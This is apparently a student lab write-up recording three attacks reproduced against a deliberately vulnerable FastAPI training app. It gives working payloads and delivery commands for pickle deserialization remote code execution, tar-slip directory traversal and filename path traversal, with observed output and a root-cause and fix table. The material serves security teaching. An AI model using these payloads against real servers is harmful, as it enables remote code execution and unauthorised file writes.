# Lab 7 — Deserialization & Filesystem Attacks: Evidence

Lecture 7 attacks (Assignment 4), reproduced against the seeded GroupPay app.
All three attacks were executed live against the server and verified by their
side effects on disk.

- Runtime: Python 3.9.6, FastAPI 0.128.8, uvicorn 0.39.0
- Server: `uvicorn app.main:app --port 8007` (cwd = `project/`)
- The pickup of relative paths (`uploads/`, `grouppay.db`) depends on cwd — see
  the `../`-count note under Attacks 2 and 3.

## Setup

```bash
cd project/
python3 -m venv .venv
.venv/bin/pip install -r requirements.txt
.venv/bin/uvicorn app.main:app --port 8007
curl -s http://localhost:8007/health
# -> {"status":"ok"}
```

---

## Attack 1 — Insecure deserialization (pickle RCE)

**Target:** `POST /api/reports/import` — `app/routers/reporting.py:21`

```python
report = pickle.loads(data)
```

`current_user(authorization)` on the line above discards its result, so the
route requires **no token at all** — an anonymous caller reaches
`pickle.loads` on attacker-controlled bytes.

### Payload

```python
import os, pickle

class RCE:
    def __reduce__(self):
        return (os.system, ('echo HACKED-L7 > /tmp/pwned',))

evil = pickle.dumps(RCE(), protocol=0)   # ASCII-only -> survives URL encoding
open('evil.pkl', 'wb').write(evil)
```

Why `protocol=0`: the endpoint declares `data: bytes`, which FastAPI binds to a
**query parameter** (there is no `Body(...)` annotation), so the payload must
ride in the URL. Higher protocols emit raw non-ASCII bytes that get corrupted
by the str->bytes round trip; protocol 0 emits pure ASCII and arrives
byte-identical.

### Delivery

```python
import urllib.parse, urllib.request

payload = open('evil.pkl', 'rb').read().decode('ascii')
url = 'http://localhost:8007/api/reports/import?' + urllib.parse.urlencode({'data': payload})
try:
    urllib.request.urlopen(urllib.request.Request(url, method='POST'))
except Exception as e:
    print(e)   # expect HTTPError: HTTP Error 500
```

### Observed result

```
HTTPError: HTTP Error 500: Internal Server Error     <- expected, see below

$ cat /tmp/pwned
HACKED-L7                                            <- server executed our command
```

The 500 is the tell, not a failure: `os.system(...)` runs *during*
`pickle.loads()` (via `__reduce__`), and only afterwards does the handler
crash on the unpickled value. The command has already executed with the
server's privileges — arbitrary command substitution makes this full RCE.

(A raw-body POST, as the early version of the demo suggested, returns 422:
`{"detail":[{"loc":["query","data"],"msg":"Field required"}]}` — proof the
parameter binding is the query string.)

---

## Attack 2 — Tar-slip (`tarfile.extractall` directory traversal)

**Target:** `POST /api/groups/{group_id}/receipt` — `app/routers/expenses.py:60-63`

```python
if file.filename.endswith(".tar"):
    with tarfile.open(path) as tar:
        tar.extractall(UPLOAD_DIR)
```

On Python 3.9, `extractall` follows member names blindly, including `..`
(Python >= 3.12 rejects them by default via extraction filters — CVE-2007-4559
remediation). The endpoint performs no authentication.

### Payload

```python
import tarfile, io

data = b'tar-slip-ok\n'
info = tarfile.TarInfo(name='../../../../../../tmp/pwned.txt')  # walks out of uploads/
info.size = len(data)
with tarfile.open('evil.tar', 'w') as t:
    t.addfile(info, io.BytesIO(data))
```

### Delivery

```bash
curl -s -X POST http://localhost:8007/api/groups/1/receipt \
  -F "file=@evil.tar;filename=receipt.tar"
```

### Observed result

```
{"stored":"uploads/receipt.tar"}       <- the archive itself is stored

$ cat /tmp/pwned.txt
tar-slip-ok                            <- extractall wrote OUTSIDE uploads/
```

> **`../`-count note:** how many `..` a member name needs depends on the
> server's cwd. Here uvicorn runs with cwd = `project/`, and `UPLOAD_DIR` is
> relative (`uploads/` lives inside it), so it takes **six** `..` to reach the
> filesystem root. On Python 3.9 an absolute member name (`/tmp/pwned.txt`)
> works too and is cwd-independent.

---

## Attack 3 — Filename path traversal (receipt upload)

**Target:** `POST /api/groups/{group_id}/receipt` — `app/routers/expenses.py:57`

```python
path = os.path.join(UPLOAD_DIR, file.filename)
with open(path, "wb") as f:
    f.write(file.file.read())
```

`os.path.join` performs no sanitization: a filename starting with `../`
escapes `uploads/` (and an absolute path is returned verbatim, discarding
`UPLOAD_DIR` entirely). No `current_user` call on this route either.

### Delivery

```bash
echo 'trav-ok' > innocent.txt
curl -s -X POST http://localhost:8007/api/groups/1/receipt \
  -F "file=@innocent.txt;filename=../../../../../../tmp/l7_traversal.txt"
```

### Observed result

```
{"stored":"uploads/../../../../../../tmp/l7_traversal.txt"}
                                     <- API echoes the traversal path back

$ cat /tmp/l7_traversal.txt
trav-ok                              <- file written outside uploads/
```

Same six-`..` cwd note as Attack 2. Skipping the `.tar` extension means no
archive handling is involved — the traversal comes purely from the filename.

---

## Root-cause map

| # | Vulnerability | File:line | Root cause | Lecture fix |
|---|---|---|---|---|
| 1 | Pickle RCE | `app/routers/reporting.py:21` | `pickle.loads` on untrusted bytes executes constructors embedded in the data | JSON interchange + size limit (slide 13) |
| 2 | Tar-slip | `app/routers/expenses.py:60-63` | `extractall` trusts member names (`..`, absolute) | Reject archives entirely (slide 20) |
| 3 | Path traversal | `app/routers/expenses.py:57` | client-controlled path joined without sanitization | `basename` + extension allowlist + server-chosen name (slide 20) |

Fixes are applied in a follow-up PR; regression tests for all three live in
`tests/`.
